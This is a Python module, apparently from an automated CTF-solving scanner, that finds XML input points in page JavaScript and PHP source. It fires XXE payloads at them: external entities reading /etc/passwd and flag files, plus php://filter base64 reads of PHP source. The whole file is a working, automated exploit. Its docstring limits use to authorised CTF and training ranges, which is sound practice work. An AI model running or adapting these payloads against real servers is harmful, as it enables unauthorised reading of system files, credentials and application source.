# -*- coding: utf-8 -*-
"""模块: XXE 注入 (XxeScanner)。

两条发现通道(全部词面/结构特征, 与具体题目无关):
  1. JS 模板发现: 页面内联 JS 拼 XML 串("<user><username>"+..) + ajax
     contentType 含 xml → 提取 url 与标签序列, 重建模板做实体注入。
     前端把用户输入嵌进 XML 发后端是 XXE 靶的标准形态。
  2. 源码驱动: ctx.sources 里出现 XML 解析器(simplexml_load_string/
     DOMDocument/xml_parse) 吃用户输入 → 对应参数整参替换为带 DOCTYPE
     的完整 XXE 文档。

利用面(in-band, 无外带依赖):
  file:// 读 flag 候选路径 / /etc/passwd 探活;
  php://filter base64 读 .php 源码(解码后过 flag 识别)。
  响应出现 DOM/simplexml 报错或内容随实体变化即记录 XXE finding。
仅用于授权 CTF 比赛 / 教育练习靶场。
"""

from __future__ import annotations

import re
from typing import Dict, List, Optional, Tuple
from urllib.parse import urljoin

import requests

from ..ctx import Ctx
from ..events import Verdict, point_match
from ..flags import b64_decode_blobs, find_flags

# JS 里的 XML 标签串: "<user><username>" / "</username><password>"
JS_TAG_RE = re.compile(r'["\']<(/?)(\w+)>["\']?')
# ajax 目标: url: "doLogin.php" (页面同时有 xml contentType 时才算)
AJAX_URL_RE = re.compile(r'url\s*:\s*["\']([^"\']+)["\']')
XML_CONTENT_RE = re.compile(r'content-?type[^"\']*(?:xml)|dataType\s*:\s*["\']xml', re.I)
# 源码侧: XML 解析器
XML_PARSER_RE = re.compile(
    r"simplexml_load_string|DOMDocument|xml_parse\s*\(|simplexml_import_dom|"
    r"XPathFactory|DocumentBuilder|lxml|ElementTree", re.I)
INPUT_TO_PARSER_RE = re.compile(
    r"(?:simplexml_load_string|xml_parse)\s*\(\s*\$?\w*\s*\(?\s*\$_(GET|POST|REQUEST)"
    r"\[['\"](\w+)['\"]\]")

# file:// 读候选: flag 常见位置 + /etc/passwd 探活
READ_FILES = ["/flag", "/flag.txt", "/flag.php", "flag", "flag.php",
              "/etc/passwd", "/var/www/html/flag.php", "/home/flag"]
FILTER_TARGETS = ["flag.php", "/flag.php", "/var/www/html/flag.php"]


class XxeScanner:
    name = "xxe"
    label = "XXE注入"

    def __init__(self, ctx: Ctx):
        self.ctx = ctx
        self.log = ctx.log
        self.cfg = ctx.cfg
        self._fired: set = set()

    # ---------- 发现: JS 模板 ----------
    def _js_templates(self) -> List[Tuple[str, List[str]]]:
        """(endpoint, 标签序列): JS 拼 XML 串 + 同脚本块有 xml ajax。"""
        out: List[Tuple[str, List[str]]] = []
        home = self.ctx.cached(self.cfg.url)
        html = (home.text if home is not None else "") or ""
        for script in re.findall(r"<script\b[^>]*>(.*?)</script>",
                                 html, re.S | re.I):
            if not XML_CONTENT_RE.search(script):
                continue
            tags: List[str] = []
            for _slash, tag in JS_TAG_RE.findall(script):
                # 开闭标签都收(JS 拼串时常见 "<root><leaf>" 开 + "</leaf>" 闭,
                # 只有闭标签带引号前缀); 顺序即模板层级
                if tag not in tags and len(tag) < 24:
                    tags.append(tag)
            if not tags:
                continue
            root = tags[0]
            children = tags[1:]
            m = AJAX_URL_RE.search(script)
            endpoint = urljoin(self.cfg.url, m.group(1)) if m else self.cfg.url
            if (endpoint, root) not in [(e, t[0]) for e, t in out]:
                out.append((endpoint, [root] + children))
        return out

    # ---------- 载荷 ----------
    @staticmethod
    def _payload(tags: List[str], uri: str) -> str:
        """DOCTYPE + 实体引用填进第一个叶子槽。"""
        root, children = tags[0], tags[1:] or [tags[0]]
        inner = "".join("<%s>&xxe;</%s>" % (t, t) for t in children)
        return ('<!DOCTYPE %s [<!ENTITY xxe SYSTEM "%s">]>'
                '<%s>%s</%s>' % (root, uri, root, inner, root))

    def _fire(self, endpoint: str, payload: str, kind: str,
              method: str = "POST", headers: Optional[Dict[str, str]] = None) -> bool:
        """发一个 XXE 载荷; 返回是否出 flag(出即停)。"""
        key = (endpoint, payload)
        if key in self._fired:
            return False
        self._fired.add(key)
        try:
            if method == "POST":
                r = self.ctx.post(endpoint, data=payload.encode(),
                                  headers=headers or
                                  {"Content-Type": "application/xml;charset=utf-8"})
            else:
                r = self.ctx.get(endpoint, params={"xxe": payload})
        except requests.RequestException:
            return False
        if r is None:
            return False
        text = r.text or ""
        where = f"{method} {endpoint} {kind}"
        self.ctx.feed(text, where)
        for chunk in [text] + b64_decode_blobs(text):
            found = find_flags(chunk, self.cfg.flag_policy)
            if found:
                for f in found:
                    self.ctx.add_flag(f, f"XXE {kind} {endpoint}")
                self.ctx.add_finding(
                    self.label, "flag",
                    f"XXE 实体注入读出 flag: {kind} @ {endpoint}",
                    payload=payload)
                return True
        # 探活/确认: 解析器报错或读到了系统文件 → XXE 确认可注入(即使没 flag)
        if re.search(r"DOMDocument|simplexml|loadXML|xml_parse|XMLSyntaxError",
                     text) or "root:" in text:
            self.ctx.add_finding(
                self.label, "xxe",
                f"XXE 注入点确认(解析器报错/文件回显): {endpoint}",
                evidence=text.strip()[:160], key=f"xxe:{endpoint}")
        return False

    # ---------- 主流程 ----------
    def run(self) -> None:
        self.deep(None)

    def deep(self, points: Optional[List[str]] = None) -> None:
        templates = self._js_templates()
        if points:
            templates = [(e, t) for e, t in templates
                         if point_match(points, e)]
        if templates:
            for endpoint, tags in templates:
                self.log.info(f"XXE JS 模板: {endpoint} 标签 {'>'.join(tags)}")
                self.ctx.add_finding(
                    self.label, "xxe",
                    f"发现 XML 输入端点(JS 模板): {endpoint}",
                    payload=self._payload(tags, "file:///etc/passwd"))
                for f in READ_FILES:
                    if self.ctx.stopped:
                        return
                    if self._fire(endpoint, self._payload(tags, "file://" + f),
                                  f"file://{f}"):
                        return
                for tgt in FILTER_TARGETS:
                    if self.ctx.stopped:
                        return
                    uri = ("php://filter/read=convert.base64-encode/"
                           "resource=" + tgt)
                    if self._fire(endpoint, self._payload(tags, uri),
                                  f"php://filter {tgt}"):
                        return
        # 源码驱动: XML 解析器直接吃参数
        for url, body in list(self.ctx.sources.items()):
            if self.ctx.stopped:
                return
            if not XML_PARSER_RE.search(body):
                continue
            for how, param in INPUT_TO_PARSER_RE.findall(body):
                # 泄露源码路径即活页面(剥备份后缀的活页面由 srcsolve 同法处理)
                base = re.sub(r"\.(bak|swp|old|txt|src|save)$", ".php",
                              url) if url.endswith((".bak", ".swp", ".old",
                                                    ".txt", ".src", ".save")) else url
                method = "GET" if how == "GET" else "POST"
                if points and not point_match(points, f"{method} {base} {param}"):
                    continue
                self.log.info(f"XXE 源码输入点: {method} {base} 参数 {param}")
                self.ctx.add_finding(
                    self.label, "xxe",
                    f"源码 XXE 输入点(XML 解析器吃参数): {method} {base} {param}",
                    key=f"xxe-src:{base}:{param}")
                # 载荷矩阵与 JS 模板通道对称: file:// 候选 + php://filter 读源码
                for f in READ_FILES:
                    if self.ctx.stopped:
                        return
                    if self._fire_param(base, param,
                                        self._param_payload("file://" + f),
                                        method):
                        return
                for tgt in FILTER_TARGETS:
                    if self.ctx.stopped:
                        return
                    uri = ("php://filter/read=convert.base64-encode/"
                           "resource=" + tgt)
                    if self._fire_param(base, param, self._param_payload(uri),
                                        method):
                        return

    @staticmethod
    def _param_payload(uri: str) -> str:
        """源码驱动通道的整参 XXE 文档(参数被整体替换成带 DOCTYPE 的 XML)。"""
        return ('<!DOCTYPE r [<!ENTITY xxe SYSTEM "%s">]><r>&xxe;</r>' % uri)

    def _fire_param(self, url: str, param: str, payload: str,
                    method: str) -> bool:
        try:
            if method == "POST":
                r = self.ctx.post(url, data={param: payload})
            else:
                r = self.ctx.get(url, params={param: payload})
        except requests.RequestException:
            return False
        if r is None:
            return False
        text = r.text or ""
        self.ctx.feed(text, f"XXE {method} {url} {param}")
        for chunk in [text] + b64_decode_blobs(text):
            found = find_flags(chunk, self.cfg.flag_policy)
            if found:
                for f in found:
                    self.ctx.add_flag(f, f"XXE 参数注入 {url} {param}")
                self.ctx.add_finding(
                    self.label, "flag",
                    f"XXE 参数注入读出 flag: {url} {param}")
                return True
        # 与 JS 模板通道同款的确认判定: 解析器报错/读到系统文件即可注入
        if re.search(r"DOMDocument|simplexml|loadXML|xml_parse|XMLSyntaxError",
                     text) or "root:" in text:
            self.ctx.add_finding(
                self.label, "xxe",
                f"XXE 注入点确认(解析器报错/文件回显): {url} {param}",
                evidence=text.strip()[:160], key=f"xxe:{url}:{param}")
        return False

    # ---------- v2 probe: 轻量通道判定 ----------
    def probe(self) -> List[Verdict]:
        """JS 模板端点每处 1 发(file:///etc/passwd 实体)判 XML 解析器是否吃;
        源码驱动通道纯本地挖点(不发请求), alive=None 静态指认。"""
        verdicts: List[Verdict] = []
        for endpoint, tags in self._js_templates()[:3]:
            if self.ctx.stopped or self.ctx.http.cancel_event.is_set():
                break
            payload = self._payload(tags, "file:///etc/passwd")
            try:
                r = self.ctx.post(endpoint, data=payload.encode(),
                                  headers={"Content-Type":
                                           "application/xml;charset=utf-8"})
            except requests.RequestException:
                r = None
            text = (r.text if r is not None else "") or ""
            self.ctx.feed(text, f"probe {endpoint}")
            alive = bool(re.search(
                r"DOMDocument|simplexml|loadXML|xml_parse|XMLSyntaxError",
                text) or "root:" in text)
            verdicts.append(Verdict(
                self.name, f"POST {endpoint}", "js-template/xml-parser", alive,
                text.strip()[:120],
                "实体注入探测: passwd 回显/解析器报错即活" if alive
                else "probe 未命中; filter 读源码矩阵 deep 才覆盖"))
        for url, body in list(self.ctx.sources.items()):
            if not XML_PARSER_RE.search(body):
                continue
            for how, param in INPUT_TO_PARSER_RE.findall(body)[:3]:
                verdicts.append(Verdict(
                    self.name, f"{how} {url} {param}", "source-param", None,
                    "源码指认 XML 解析器吃参", "静态判定, deep 发载荷验证"))
        return verdicts
